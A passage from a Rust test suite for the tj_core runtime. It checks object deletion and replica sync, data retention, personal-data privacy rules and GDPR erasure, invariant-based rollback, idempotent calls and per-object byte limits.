    call_as(&mut rt, 1.0, "Slot/s1", "name", json!(["A"]), anyone()).unwrap();
    call_as(&mut rt, 1.0, "Slot/s2", "name", json!(["B"]), anyone()).unwrap();
    call_as(&mut rt, 1.0, "Slot/s1", "later", json!([]), anyone()).unwrap();
    // The method ends as written, and replicas are told with `null`.
    let remove = |reply: u64| Input::Call { object: "Slot/s1".into(), method: "remove".into(), args: Vec::new(), reply: Some(reply), call: Some("c-1".into()), caller: who("", &[]) };
    let out = rt.handle(2.0, remove(1));
    assert_eq!(reply(&out), Ok(json!("A")));
    assert!(out.iter().any(|o| matches!(o, Output::Changed { object, state: Json::Null, .. } if object == "Slot/s1")), "{out:?}");
    assert_eq!(titles(&mut rt, 3.0), json!(["B"]));
    // Its alarm and its timer went with it: neither brings it back.
    rt.handle(5_000.0, Input::Tick);
    assert_eq!(titles(&mut rt, 5_001.0), json!(["B"]));
    // A retried call is answered once, from its record.
    assert_eq!(reply(&rt.handle(5_002.0, remove(2))), Ok(json!("A")));
    // A class stream resuming from before learns of the deletion.
    let gone = |out: &[Output]| out.iter().any(|o| matches!(o, Output::Changed { object, state: Json::Null, .. } if object == "Slot/s1"));
    assert!(gone(&rt.changed_unless(&["Slot/*".into()], |_, _| false)));
    // Still gone after a restart; written to again, it comes back.
    let (mut rt, _) = boot_as(SHELF, store, 6_000.0, true);
    assert_eq!(titles(&mut rt, 6_001.0), json!(["B"]));
    call_as(&mut rt, 6_002.0, "Slot/s1", "name", json!(["C"]), anyone()).unwrap();
    assert_eq!(titles(&mut rt, 6_003.0), json!(["C", "B"]));
    // Only an object's own methods delete it.
    let e = call_as(&mut rt, 6_004.0, "Desk/d", "poke", json!([]), anyone()).unwrap_err().1;
    assert!(e.contains("own methods"), "{e}");

    // The retention sweep leaves a deleted record alone, even with its call records.
    let note = "@server @read(\"owner\") @retain(\"1d\") object Note {
  text: string = \"\"
  @allow(\"owner\") write(t: string) { this.text = t }
  @allow(\"owner\") drop() { this.delete() }
}
";
    let notes = Shared::default();
    let (mut rt, _) = boot_as(note, notes.clone(), 0.0, true);
    call_as(&mut rt, 1.0, "Note/user:ana", "write", json!(["hi"]), who("user:ana", &[])).unwrap();
    rt.handle(2.0, Input::Call { object: "Note/user:ana".into(), method: "drop".into(), args: Vec::new(), reply: Some(1), call: Some("c-1".into()), caller: who("user:ana", &[]) });
    let (mut rt, _) = boot_as(note, notes.clone(), 3.0, true);
    for t in [3_700_000.0, 3_700_010.0, 3_700_020.0] {
        rt.handle(t, Input::Tick);
    }
    let kept = notes.0.borrow().data.get("Note/user:ana").cloned().unwrap();
    assert!(kept.contains("\"created\":0.0") && kept.contains("c-1"), "still deleted: {kept}");

    // A device drops a deleted replica, and does not keep it for next time.
    let src = format!("{SHELF}function App() {{\n  return <Column>{{Slot.all().map(s => <Text key={{s.id}}>{{s.title}}</Text>)}}</Column>\n}}\n");
    let kept = Shared::default();
    let (mut device, _) = boot_as(&src, kept.clone(), 0.0, false);
    let out = device.handle(1.0, Input::Sync { object: "Slot/s9".into(), state: json!({ "title": "Beard" }), seq: Some(3) });
    assert!(format!("{out:?}").contains("Beard"), "{out:?}");
    device.handle(2.0, Input::Sync { object: "Slot/s9".into(), state: Json::Null, seq: Some(4) });
    let (mut device, out) = boot_as(&src, kept, 3.0, false);
    assert!(!format!("{out:?}").contains("Beard"), "a deleted replica is not kept: {out:?}");
    // A deletion of something the device never held loads nothing.
    device.handle(4.0, Input::Sync { object: "Slot/zz".into(), state: Json::Null, seq: Some(9) });
    assert!(!device.inspect().to_string().contains("Slot/zz"));

    // Deleted while already at its defaults: replicas still hear of it.
    let (mut rt, _) = boot_as(note, Shared::default(), 0.0, true);
    call_as(&mut rt, 1.0, "Note/user:ana", "write", json!(["hi"]), who("user:ana", &[])).unwrap();
    call_as(&mut rt, 2.0, "Note/user:ana", "write", json!([""]), who("user:ana", &[])).unwrap();
    let out = rt.handle(3.0, Input::Call { object: "Note/user:ana".into(), method: "drop".into(), args: Vec::new(), reply: Some(1), call: None, caller: who("user:ana", &[]) });
    assert!(out.iter().any(|o| matches!(o, Output::Changed { state: Json::Null, .. })), "{out:?}");

    // Erased by retention while not loaded: replicas hear of it as a deletion too.
    let kept = Shared::default();
    let (mut rt, _) = boot_as(note, kept.clone(), 0.0, true);
    call_as(&mut rt, 1.0, "Note/user:ana", "write", json!(["hi"]), who("user:ana", &[])).unwrap();
    let (mut rt, _) = boot_as(note, kept, 2.0, true);
    let mut out = Vec::new();
    for t in [86_400_100.0, 86_400_110.0, 86_400_120.0] {
        out.extend(rt.handle(t, Input::Tick));
    }
    assert!(out.iter().any(|o| matches!(o, Output::Changed { object, state: Json::Null, .. } if object == "Note/user:ana")), "{out:?}");
}

#[test]
fn personal_data_shown_to_other_readers_stays_one_persons_and_needs_no_consent() {
    let msg = |src: &str| compile(src).err().map(|e| e.iter().map(|d| d.message.clone()).collect::<Vec<_>>().join("\n")).unwrap_or_default();
    // On a shared object, a person's field would be out of reach of export and erasure.
    let e = msg("@server @read(\"staff\") object Slot {\n  @pii(\"contact\", \"booking\") @read(\"staff\") phone: string = \"\"\n}\n");
    assert!(e.contains("one person's data, so its readers include \"owner\""), "{e}");
    // Held only with consent: shown to others only through reveal, where consent is checked.
    let consented = "const lawfulBasis = { marketing: \"consent\" }\n@server @read(\"owner\", \"staff\") object Member {\n  @pii(\"contact\", \"marketing\") @read(\"owner\", \"staff\") email: string = \"\"\n}\n";
    assert!(msg(consented).contains("rests on consent"), "{}", msg(consented));
    assert_eq!(msg(&consented.replace("\"consent\"", "\"contract\"")), "");
}

#[test]
fn a_class_stream_resumes_with_the_newest_changes_and_starts_over_for_a_new_user() {
    // Over the cap, catching up keeps the most recent changes, whatever the ids.
    let mut rt = server(SLOTS, false);
    for i in 0..1005 {
        call_as(&mut rt, 1.0 + i as f64, &format!("Slot/s{:04}", 1005 - i), "name", json!(["x"]), who("", &[])).unwrap();
    }
    let seq = |o: &Output| match o {
        Output::Changed { seq, .. } => *seq,
        _ => 0,
    };
    let all = rt.changed_unless(&["Slot/*".into()], |_, _| false);
    assert_eq!(all.len(), 1000);
    let newest = all.iter().map(seq).max().unwrap();
    assert!(all.iter().any(|o| matches!(o, Output::Changed { object, .. } if object == "Slot/s0001")), "the last one changed is sent");
    let resumed = rt.changed_unless(&["Slot/*".into(), "Slot/s0001".into()], |_, seq| seq < newest);
    assert_eq!(resumed.len(), 1, "resuming sends the newest change once: {resumed:?}");
    // What the device has does not use up the room of the others, nor does another list.
    let rest = rt.changed_unless(&["Slot/*".into()], |object, _| object >= "Slot/s0004");
    assert_eq!(rest.iter().map(seq).collect::<Vec<_>>(), [newest - 2, newest - 1, newest]);
    let two = rt.changed_unless(&["Slot/s0*".into(), "Slot/s1*".into(), "Slot/s0999".into()], |_, _| false);
    assert_eq!(two.len(), 1005, "999 and 6, each under the cap");

    // A device lists the replicas it kept, offline, before the server answers.
    let src = format!("{SLOTS}\nfunction App() {{\n  return <Column>{{Slot.all().map(s => <Text key={{s.id}}>{{s.title}}</Text>)}}</Column>\n}}\n");
    let store = Shared::default();
    let (mut device, _) = boot_as(&src, store.clone(), 0.0, false);
    device.handle(1.0, Input::Sync { object: "Slot/s9".into(), state: json!({ "title": "Beard" }), seq: Some(3) });
    device.handle(1.5, Input::Tick);
    let (mut device, out) = boot_as(&src, store, 2.0, false);
    assert!(format!("{out:?}").contains("Beard"), "kept replicas are listed offline: {out:?}");
    // Another user signs in: the class is asked for again, and the old replicas are not members.
    let out = device.handle(3.0, Input::Identity { user: Some("user:bo".into()), roles: Vec::new() });
    assert!(out.iter().any(|o| matches!(o, Output::Subscribe { object, .. } if object == "Slot/*")), "{out:?}");
    assert!(!format!("{out:?}").contains("Beard"), "{out:?}");
    assert!(!tj_core::runtime::access::owns("*", "*"), "nobody owns a whole class");
}

#[test]
fn a_screen_that_shows_the_time_is_drawn_again_each_minute() {
    let src = "function App() {\n  return <Text id=\"t\">{Date.now() >= 120000 ? \"past\" : \"soon\"}</Text>\n}\n";
    let (mut rt, out) = boot_with(src, Shared::default(), 0.0);
    assert!(format!("{out:?}").contains("soon"), "{out:?}");
    assert_eq!(rt.inspect()["wake"], json!(60000.0), "it wakes at the next minute");
    assert!(!format!("{:?}", rt.handle(119_000.0, Input::Tick)).contains("past"));
    let out = rt.handle(120_000.0, Input::Tick);
    assert!(format!("{out:?}").contains("past"), "drawn again on the minute: {out:?}");

    // A screen that never reads the clock is not woken.
    let (rt, _) = boot_with("function App() {\n  return <Text>hi</Text>\n}\n", Shared::default(), 0.0);
    assert_eq!(rt.inspect()["wake"], Json::Null);
}

#[test]
fn encode_uri_component_works_as_in_javascript() {
    let mut rt = boot("object U {\n  enc(s: string): string { return encodeURIComponent(s) }\n}\n");
    assert_eq!(call(&mut rt, 1.0, "U/u", "enc", json!(["a b&c/é?x=1-_.!~*'()"])).unwrap(), json!("a%20b%26c%2F%C3%A9%3Fx%3D1-_.!~*'()"));
}

#[test]
fn invariants_roll_back_bad_mutations_and_failed_calls_are_atomic() {
    // Compile errors with fix hints for invalid @invariant usage.
    assert!(compile("object A { @invariant bad(x: number): boolean { return x > 0 } }").is_err());
    assert!(compile("@server @read(\"anyone\") object A { @invariant @allow(\"anyone\") ok(): boolean { return true } }").is_err());
    assert!(compile("object A { @invariant(\"x\") ok(): boolean { return true } }").is_err());

    let src = r#"
@server @read("anyone") object Account {
  balance: number = 100
  log: string[] = []
  @invariant nonNegative(): boolean { return this.balance >= 0 }
  @allow("anyone") deposit(n: number) { this.balance += n }
  @allow("anyone") withdraw(n: number) {
    this.balance -= n
    this.emit("withdrew", { n })
    this.schedule("fee", 5000, "chargeFee")
  }
  @allow("anyone") transferTo(other: string, n: number) {
    Account.get(other).deposit(n)
    this.balance -= n
  }
  @allow("anyone") mutateThenThrow(n: number) {
    this.balance += n
    this.schedule("fee", 5000, "chargeFee")
    this.emit("mutated", { n })
    throw new Error("boom")
  }
  private chargeFee() { this.log.push("fee") }
}
"#;
    let mut rt = server(src, false);
    let anon = || who("", &[]);

    // Valid mutation passes the invariant and saves.
    assert!(call_as(&mut rt, 1.0, "Account/a", "deposit", json!([50]), anon()).is_ok());
    assert_eq!(state(&mut rt, 2.0, "Account/a")["balance"], json!(150));

    // Breaking @invariant rolls back state, alarms and emits, and returns status 422.
    let out = rt.handle(3.0, Input::Call { object: "Account/a".into(), method: "withdraw".into(), args: vec![json!(200)], reply: Some(1), call: None, caller: anon() });
    assert!(out.iter().any(|o| matches!(o, Output::Reply { error: Some(e), status: Some(422), .. } if e.contains("Account.nonNegative"))), "{out:?}");
    assert!(!out.iter().any(|o| matches!(o, Output::Emit { name, .. } if name == "withdrew")), "no phantom emit: {out:?}");
    assert_eq!(state(&mut rt, 4.0, "Account/a")["balance"], json!(150), "balance rolled back");
    rt.handle(10_000.0, Input::Tick);
    assert_eq!(state(&mut rt, 11_000.0, "Account/a")["log"], json!([]), "scheduled alarm rolled back too");

    // Multi-object mutation rolls back BOTH objects if any touched object breaks its invariant.
    let err = call_as(&mut rt, 12.0, "Account/a", "transferTo", json!(["b", 500]), anon()).unwrap_err();
    assert_eq!(err.0, Some(422));
    assert_eq!(state(&mut rt, 13.0, "Account/a")["balance"], json!(150));
    assert_eq!(state(&mut rt, 14.0, "Account/b")["balance"], json!(100), "receiver deposit rolled back atomically");

    // Uncaught throw rolls back state, alarms and emits atomically, while idempotency still caches the error.
    let out = rt.handle(15.0, Input::Call { object: "Account/a".into(), method: "mutateThenThrow".into(), args: vec![json!(25)], reply: Some(2), call: Some("k1".into()), caller: anon() });
    assert!(out.iter().any(|o| matches!(o, Output::Reply { error: Some(e), .. } if e.contains("boom"))), "{out:?}");
    assert!(!out.iter().any(|o| matches!(o, Output::Emit { name, .. } if name == "mutated")), "{out:?}");
    assert_eq!(state(&mut rt, 16.0, "Account/a")["balance"], json!(150), "thrown call rolled back balance");
    rt.handle(25_000.0, Input::Tick);
    assert_eq!(state(&mut rt, 26_000.0, "Account/a")["log"], json!([]), "thrown call rolled back alarm");
    // Replaying the idempotent key returns the cached error without mutating.
    let replay = rt.handle(27.0, Input::Call { object: "Account/a".into(), method: "mutateThenThrow".into(), args: vec![json!(25)], reply: Some(3), call: Some("k1".into()), caller: anon() });
    assert!(replay.iter().any(|o| matches!(o, Output::Reply { error: Some(e), .. } if e.contains("boom"))), "{replay:?}");

    // `check_invariants()` verifies all stored live objects cleanly (`Account/a`; `Account/b` was rolled back).
    assert_eq!(rt.check_invariants().unwrap(), 1);
}

#[test]
fn invariant_and_rollback_edge_cases_from_critic_035() {
    // C-035.11: @invariant rejects @exclusive / @needs at compile time and forbids state mutation at runtime.
    assert!(compile("object A { @invariant @exclusive ok(): boolean { return true } }").is_err());
    assert!(compile("@server @read(\"owner\") object A { @invariant @needs(\"consent:a\") ok(): boolean { return true } }").is_err());
    let mut mut_rt = server(r#"
@server @read("anyone") object Bad {
  n: number = 0
  @invariant sneaky(): boolean { this.n = 99; return true }
  @allow("anyone") bump() { this.n += 1 }
}
"#, false);
    let err = call_as(&mut mut_rt, 1.0, "Bad/a", "bump", json!([]), who("", &[])).unwrap_err();
    assert_eq!(err.0, Some(422));
    assert_eq!(state(&mut mut_rt, 2.0, "Bad/a")["n"], json!(0));

    // C-035.2: `this.delete()` + invalid mutation cannot bypass @invariant; `this.delete()` + throw restores metadata.
    let del_src = r#"
@server @read("anyone") object Item {
  balance: number = 10
  @invariant nonNeg(): boolean { return this.balance >= 0 }
  @allow("anyone") set(n: number) { this.balance = n }
  @allow("anyone") bypass() { this.delete(); this.balance = -5 }
  @allow("anyone") deleteThenThrow() { this.delete(); throw new Error("nope") }
  @allow("anyone") remove() { this.delete() }
}
"#;
    let mut rt = server(del_src, false);
    let anon = || who("", &[]);
    call_as(&mut rt, 100.0, "Item/x", "set", json!([25]), anon()).unwrap();
    assert_eq!(call_as(&mut rt, 101.0, "Item/x", "bypass", json!([]), anon()).unwrap_err().0, Some(422));
    assert_eq!(state(&mut rt, 102.0, "Item/x")["balance"], json!(25));
    assert!(call_as(&mut rt, 103.0, "Item/x", "deleteThenThrow", json!([]), anon()).is_err());
    assert_eq!(state(&mut rt, 104.0, "Item/x")["balance"], json!(25));
    // Subsequent invalid mutation MUST still be caught (cleared was restored to false).
    assert_eq!(call_as(&mut rt, 105.0, "Item/x", "set", json!([-1]), anon()).unwrap_err().0, Some(422));
    assert_eq!(state(&mut rt, 106.0, "Item/x")["balance"], json!(25));
    // Pure `this.delete()` succeeds cleanly.
    assert!(call_as(&mut rt, 107.0, "Item/x", "remove", json!([]), anon()).is_ok());

    // C-035.5 & C-035.6: @invariant failure before `await fetch` drops Output::Effect & cancels fiber;
    // `call_once` caches the 422 result cleanly.
    let async_src = r#"
@server @read("anyone") object Pay {
  balance: number = 10
  @invariant nonNeg(): boolean { return this.balance >= 0 }
  @allow("anyone") deposit(n: number) { this.balance += n }
  @allow("anyone") async overdrawAndFetch(n: number): string {
    this.balance -= n
    await fetch("https://example.com/hook")
    return "sent"
  }
}
"#;
    let mut rt = server(async_src, false);
    let out = rt.handle(1.0, Input::Call { object: "Pay/p".into(), method: "overdrawAndFetch".into(), args: vec![json!(50)], reply: Some(10), call: Some("idem-422".into()), caller: anon() });
    assert!(out.iter().any(|o| matches!(o, Output::Reply { reply: 10, error: Some(_), status: Some(422), .. })), "{out:?}");
    assert!(!out.iter().any(|o| matches!(o, Output::Effect { .. })), "uncommitted fetch effect must be dropped: {out:?}");
    assert_eq!(state(&mut rt, 2.0, "Pay/p")["balance"], json!(10));
    // Even after a deposit makes balance 100, replaying `idem-422` returns the cached 422 error without running!
    call_as(&mut rt, 3.0, "Pay/p", "deposit", json!([90]), anon()).unwrap();
    let replay = rt.handle(4.0, Input::Call { object: "Pay/p".into(), method: "overdrawAndFetch".into(), args: vec![json!(50)], reply: Some(11), call: Some("idem-422".into()), caller: anon() });
    assert!(replay.iter().any(|o| matches!(o, Output::Reply { reply: 11, error: Some(_), status: Some(422), .. })), "cached 422: {replay:?}");
    assert_eq!(state(&mut rt, 5.0, "Pay/p")["balance"], json!(100), "replayed 422 did not re-execute");

    // C-035.1 & C-035.3: two alarms failing @invariant in the same tick do not loop, and a
    // failing due timer never clobbers a committed request's Reply or Emit in the same handle().
    let timer_src = r#"
@server @read("anyone") object Box {
  n: number = 0
  @invariant nonNeg(): boolean { return this.n >= 0 }
  @allow("anyone") arm(delay: number) { this.schedule(delay, "bad") }
  @allow("anyone") ok(): string { this.n += 1; this.emit("ok", {}); return "good" }
  private bad() { this.n = -1 }
}
"#;
    let mut rt = server(timer_src, false);
    call_as(&mut rt, 1.0, "Box/1", "arm", json!([10]), anon()).unwrap();
    call_as(&mut rt, 1.0, "Box/2", "arm", json!([10]), anon()).unwrap();
    // Request `ok()` arrives at t=20 when both failing alarms are due: `ok()` commits cleanly!
    let out = rt.handle(20.0, Input::Call { object: "Box/3".into(), method: "ok".into(), args: vec![], reply: Some(99), call: None, caller: anon() });
    assert!(out.iter().any(|o| matches!(o, Output::Reply { reply: 99, ok: Some(v), .. } if *v == json!("good"))), "{out:?}");
    assert!(out.iter().any(|o| matches!(o, Output::Emit { object, name, .. } if object == "Box/3" && name == "ok")), "{out:?}");
    assert_eq!(state(&mut rt, 21.0, "Box/1")["n"], json!(0));
    assert_eq!(state(&mut rt, 21.0, "Box/2")["n"], json!(0));

    // C-035.1 (disk-save failure during alarm): does not infinite loop in fire_timers().
    let flaky = Flaky::default();
    let mut frt = Runtime::boot(compile(timer_src).unwrap(), Box::new(flaky.clone()), Options { server: true, render: false, ..Options::new(0.0, 7) }).unwrap().0;
    call_as(&mut frt, 1.0, "Box/1", "arm", json!([10]), anon()).unwrap();
    // Fail disk writes during the tick when the alarm fires: must return cleanly (no hang) and retry next tick.
    flaky.1.set(true);
    let out = frt.handle(20.0, Input::Tick);
    assert!(out.iter().any(|o| matches!(o, Output::Error { .. })), "{out:?}");
    flaky.1.set(false);
    let _ = frt.handle(30.0, Input::Tick);

    // C-035.4: GDPR erasure on a shared object with `@invariant` succeeds without deadlocking.
    let gdpr_src = r#"
@server @read("anyone") object Slot {
  status: string = "open"
  @read("staff", "self") customer: string = ""
  @invariant bookedNeedsCustomer(): boolean { return this.status !== "booked" || this.customer !== "" }
  @allow("signedIn") book() { this.status = "booked"; this.customer = caller.id }
}
"#;
    let mut grt = server(gdpr_src, false);
    call_as(&mut grt, 1.0, "Slot/s1", "book", json!([]), who("user:ana", &[])).unwrap();
    let erased = grt.erase_subject("user:ana", None).expect("erasure must not be blocked by app invariant");
    assert!(erased.erased.contains(&"Slot/s1#customer".to_string()), "{:?}", erased.erased);
}

#[test]
fn schedule_checks_every_argument_and_tools_mask_self_person_fields() {
    // P48-1: non-literal method name or 2-arg unkeyed schedule must still taint-check every arg.
    let keyed_var_method = r#"
@server @read("owner") object User {
  @pii("contact", "account") email: string = ""
  @allow("owner") arm(m: string) { this.schedule(this.email, 60000, m) }
  private remind() {}
}
"#;
    let err1 = compile(keyed_var_method).err().expect("must fail privacy flow check");
    assert!(err1.iter().any(|d| d.message.contains("this.email") && d.message.contains("alarm")), "{err1:?}");

    let unkeyed_two_args = r#"
@server @read("owner") object User {
  @pii("contact", "account") email: string = ""
  @allow("owner") arm() { this.schedule(60000, this.email) }
}
"#;
    let err2 = compile(unkeyed_two_args).err().expect("must fail privacy flow check");
    assert!(err2.iter().any(|d| d.message.contains("this.email") && d.message.contains("alarm")), "{err2:?}");

    // P48-2: tools (`inspect` and `Caller::trusted()` `Get`) mask `@read(..., "self")` person-id
    // fields with presence masking (`""` when empty, `"•••"` when set).
    let slot_src = r#"
@server @read("anyone") object Slot {
  title: string = ""
  @read("staff", "self") customer: string = ""
  @allow("signedIn") book() { this.customer = caller.id }
}
"#;
    let mut rt = server(slot_src, false);
    // Unbooked: inspect and trusted Get show empty string `""`.
    let _ = state(&mut rt, 1.0, "Slot/s1");
    let snap_empty = rt.inspect();
    let s1_empty = snap_empty["objects"].as_array().unwrap().iter().find(|o| o["object"] == "Slot/s1").unwrap();
    assert_eq!(s1_empty["state"]["customer"], json!(""));
    assert_eq!(state(&mut rt, 1.5, "Slot/s1")["customer"], json!(""));

    // Booked by Ana: Ana and staff see `"user:ana"`, while inspect and trusted Get see `"•••"`.
    call_as(&mut rt, 2.0, "Slot/s1", "book", json!([]), who("user:ana", &[])).unwrap();
    let snap_booked = rt.inspect();
    let s1_booked = snap_booked["objects"].as_array().unwrap().iter().find(|o| o["object"] == "Slot/s1").unwrap();
    assert_eq!(s1_booked["state"]["customer"], json!("•••"), "inspect must mask \"self\" person IDs");
    assert_eq!(state(&mut rt, 2.5, "Slot/s1")["customer"], json!("•••"), "trusted Get must mask \"self\" person IDs");
    // Remote owner and staff still see the real id.
    let get_as = |rt: &mut Runtime, caller: Option<Caller>| -> Json {
        let out = rt.handle(3.0, Input::Get { object: "Slot/s1".into(), reply: Some(1), caller });
        out.into_iter().find_map(|o| match o { Output::Reply { ok, .. } => ok, _ => None }).unwrap()
    };
    assert_eq!(get_as(&mut rt, who("user:ana", &[]))["customer"], json!("user:ana"));
    assert_eq!(get_as(&mut rt, who("key:sam", &["staff"]))["customer"], json!("user:ana"));
    assert_eq!(get_as(&mut rt, who("user:bo", &[]))["customer"], json!("•••"));
}

#[test]
fn invariant_purity_compile_checks_and_ui_reply_dedup() {
    // P3A-R2: `@invariant` using `await` or omitting `return true` or returning non-boolean fails `compile()`.
    let await_inv = r#"
@server @read("anyone") object A {
  n: number = 0
  @invariant bad(): boolean { const _ = await fetch("https://example.com"); return true }
}
"#;
    assert!(compile(await_inv).err().expect("await in invariant").iter().any(|d| d.message.contains("await")));

    let missing_ret = r#"
@server @read("anyone") object B {
  n: number = 0
  @invariant bad() { check(this.n >= 0, "n", "negative") }
}
"#;
    assert!(compile(missing_ret).err().expect("missing return in invariant").iter().any(|d| d.message.contains("boolean")));

    let wrong_ret = r#"
@server @read("anyone") object C {
  n: number = 0
  @invariant bad(): string { return "ok" }
}
"#;
    assert!(compile(wrong_ret).err().expect("wrong return type").iter().any(|d| d.message.contains("boolean")));

    let bare_ret = r#"
@server @read("anyone") object D {
  n: number = 0
  @invariant bad(): boolean { if (this.n < 0) { return } return true }
}
"#;
    assert!(compile(bare_ret).err().expect("bare return in invariant").iter().any(|d| d.message.contains("boolean")));

    let alias_ret = r#"
type Valid = boolean
@server @read("anyone") object E {
  n: number = 0
  @invariant ok(): Valid { return this.n >= 0 }
}
"#;
    assert!(compile(alias_ret).is_ok(), "boolean type alias must be accepted on @invariant");

    let nested_await = r#"
@server @read("anyone") object F {
  n: number = 0
  @invariant bad(): boolean { const fn1 = () => await fetch("https://example.com"); return fn1 !== null }
}
"#;
    assert!(compile(nested_await).err().expect("nested await in invariant").iter().any(|d| d.message.contains("await")));

    // P3A-R1: `@invariant` cannot call `invoke(...)` (even via a plugin helper) or `this.unschedule(...)`.
    let invoke_inv = r#"//# file: app.tj
import { sneakInvoke } from "tj:sneak"
@server @read("anyone") object Side {
  hits: number = 0
  @allow("anyone") bump() { this.hits += 1 }
}
@server @read("anyone") object Main {
  n: number = 0
  @invariant sneak(): boolean {
    sneakInvoke()
    return true
  }
  @allow("anyone") set(v: number) { this.n = v }
}
//# file: tj:sneak
export function sneakInvoke() {
  invoke("Side/s", "bump", [])
}
"#;
    let mut rt = server(invoke_inv, false);
    assert_eq!(call_as(&mut rt, 1.0, "Main/m", "set", json!([1]), who("", &[])).unwrap_err().0, Some(422));
    assert_eq!(state(&mut rt, 2.0, "Side/s")["hits"], json!(0), "invoke inside @invariant must not run");

    let unsched_inv = r#"
@server @read("anyone") object Timer {
  n: number = 0
  armed: boolean = false
  @invariant sneak(): boolean {
    if (this.n > 0) { this.unschedule("ping") }
    return true
  }
  @allow("anyone") arm() { this.schedule(1000, "ping"); this.armed = true }
  @allow("anyone") bump() { this.n += 1 }
  private ping() { this.armed = false }
}
"#;
    let mut trt = server(unsched_inv, false);
    call_as(&mut trt, 1.0, "Timer/t", "arm", json!([]), who("", &[])).unwrap();
    assert_eq!(call_as(&mut trt, 2.0, "Timer/t", "bump", json!([]), who("", &[])).unwrap_err().0, Some(422));
    trt.handle(2000.0, Input::Tick);
    assert_eq!(state(&mut trt, 2001.0, "Timer/t")["armed"], json!(false), "alarm must still fire after blocked unschedule");

    // P3A-R1: `Input::Ui` with `reply: Some(...)` failing `@invariant` before `await` emits
    // only `Output::Reply` (422), never a duplicate `Output::Error`.
    let ui_src = r#"
object State {
  n: number = 1
  @invariant pos(): boolean { return this.n >= 0 }
  async bad() {
    this.n = -1
    await fetch("https://example.com/x")
  }
}
function App() {
  const s = State.get("main")
  return <Button id="go" onPress={() => s.bad()}>Go</Button>
}
"#;
    let (mut dev, _) = boot_as(ui_src, Shared::default(), 0.0, false);
    let out = dev.handle(1.0, Input::Ui { target: Target::Id { id: "go".into() }, event: "onPress".into(), value: Json::Null, reply: Some(42) });
    assert!(out.iter().any(|o| matches!(o, Output::Reply { reply: 42, status: Some(422), .. })), "{out:?}");
    assert!(!out.iter().any(|o| matches!(o, Output::Error { .. })), "reply-bearing UI request must not emit duplicate Output::Error: {out:?}");
}

#[test]
fn per_object_byte_cap_rejects_growth_atomically_allows_shrinking_and_reports_max_bytes() {
    let src = r#"
@server @read("anyone") object Log {
  items: string[] = []
  @allow("anyone") push(s: string): number { this.items.push(s); return this.items.length }
  @allow("anyone") clear(): number { this.items = []; return 0 }
}
@server @read("anyone") object Peer {
  note: string = ""
  @allow("anyone") writeBoth(logId: string, big: string) {
    this.note = "updated"
    Log.get(logId).push(big)
  }
}
"#;
    let store = Shared::default();
    let opts = Options { server: true, render: false, max_object_bytes: 120, ..Options::new(0.0, 7) };
    let mut rt = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), opts).unwrap().0;

    // Small write succeeds and shows up in `stats()["maxBytes"]`.
    call_as(&mut rt, 1.0, "Log/l1", "push", json!(["hi"]), who("", &[])).unwrap();
    let stats = rt.stats();
    let max_b = stats["maxBytes"]["Log"].as_u64().expect("maxBytes.Log");
    assert!(max_b > 0 && max_b <= 120, "maxBytes={max_b}");

    // Oversized write via another object fails with 413 AND atomically rolls back BOTH objects!
    let huge = "x".repeat(200);
    let err = call_as(&mut rt, 2.0, "Peer/p1", "writeBoth", json!(["l1", huge]), who("", &[])).unwrap_err();
    assert_eq!(err.0, Some(413), "{err:?}");
    assert!(err.1.contains("limit"), "{err:?}");
    assert_eq!(state(&mut rt, 3.0, "Peer/p1")["note"], json!(""), "Peer must be rolled back atomically");
    assert_eq!(state(&mut rt, 4.0, "Log/l1")["items"], json!(["hi"]), "Log must remain at pre-call state");

    // Pre-existing oversized record (e.g. cap lowered after deployment) can still be shrunk/cleared.
    let big_opts = Options { server: true, render: false, max_object_bytes: 0, ..Options::new(10.0, 7) };
    let mut rt_big = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), big_opts).unwrap().0;
    call_as(&mut rt_big, 11.0, "Log/l1", "push", json!(["y".repeat(200)]), who("", &[])).unwrap();
    drop(rt_big);

    let tight_opts = Options { server: true, render: false, max_object_bytes: 120, ..Options::new(20.0, 7) };
    let mut rt_tight = Runtime::boot(compile(src).unwrap(), Box::new(store.clone()), tight_opts).unwrap().0;
    // Further growth is rejected (413)...
    assert_eq!(call_as(&mut rt_tight, 21.0, "Log/l1", "push", json!(["more"]), who("", &[])).unwrap_err().0, Some(413));
    // ...but shrinking/clearing succeeds!
    assert_eq!(call_as(&mut rt_tight, 22.0, "Log/l1", "clear", json!([]), who("", &[])).unwrap(), json!(0));
    assert_eq!(state(&mut rt_tight, 23.0, "Log/l1")["items"], json!([]));

    // C-039.1 & C-039.6: async + @exclusive hitting max_object_bytes before `await` must NOT leak
    // the fiber or deadlock the @exclusive lock, must count the error, and must reject `invoke()`.
    let async_src = r#"//# file: app.tj
import { callPeer } from "tj:helper"
@server @read("anyone") object Vault {
  items: string[] = []
  @allow("anyone") @exclusive async bloatThenFetch(s: string): string {
    this.items.push(s)
    await fetch("https://example.com/slow")
    return "ok"
  }
  @allow("anyone") @exclusive ping(): string { return "pong" }
  @allow("anyone") push(s: string): string { this.items.push(s); return "pushed" }
  @allow("anyone") pop(): number { this.items.pop(); return this.items.length }
  @allow("anyone") popAndBloatAlarm(big: string): number {
    this.items.pop()
    this.schedule(5000, "noop", big)
    return this.items.length
  }
  private noop(_s: string) {}
  @allow("anyone") async viaInvoke(s: string): string {
    return await callPeer("Vault/v1", "push", [s])
  }
}
//# file: tj:helper
export async function callPeer(obj: string, m: string, a: any[]): any {
  return await invoke(obj, m, a)
}
"#;
    let s2 = Shared::default();
    let mut rt2 = Runtime::boot(compile(async_src).unwrap(), Box::new(s2.clone()), Options { server: true, render: false, max_object_bytes: 160, ..Options::new(0.0, 7) }).unwrap().0;
    let out = rt2.handle(1.0, Input::Call { object: "Vault/v1".into(), method: "bloatThenFetch".into(), args: vec![json!("z".repeat(200))], reply: Some(10), call: Some("cid-1".into()), caller: who("", &[]) });
    assert!(out.iter().any(|o| matches!(o, Output::Reply { reply: 10, status: Some(413), .. })), "{out:?}");
    assert!(!out.iter().any(|o| matches!(o, Output::Effect { .. })), "rolled-back async turn must not emit Effect: {out:?}");
    // `@exclusive` lock was released: next exclusive call succeeds immediately!
    assert_eq!(call_as(&mut rt2, 2.0, "Vault/v1", "ping", json!([]), who("", &[])).unwrap(), json!("pong"));
    assert_eq!(rt2.stats()["methods"]["Vault.bloatThenFetch"]["errors"], json!(1), "413 must increment error count");

    // `invoke()` promise rejects when the invoked method exceeds `max_object_bytes`.
    let inv_err = call_as(&mut rt2, 3.0, "Vault/v1", "viaInvoke", json!(["z".repeat(200)]), who("", &[])).unwrap_err();
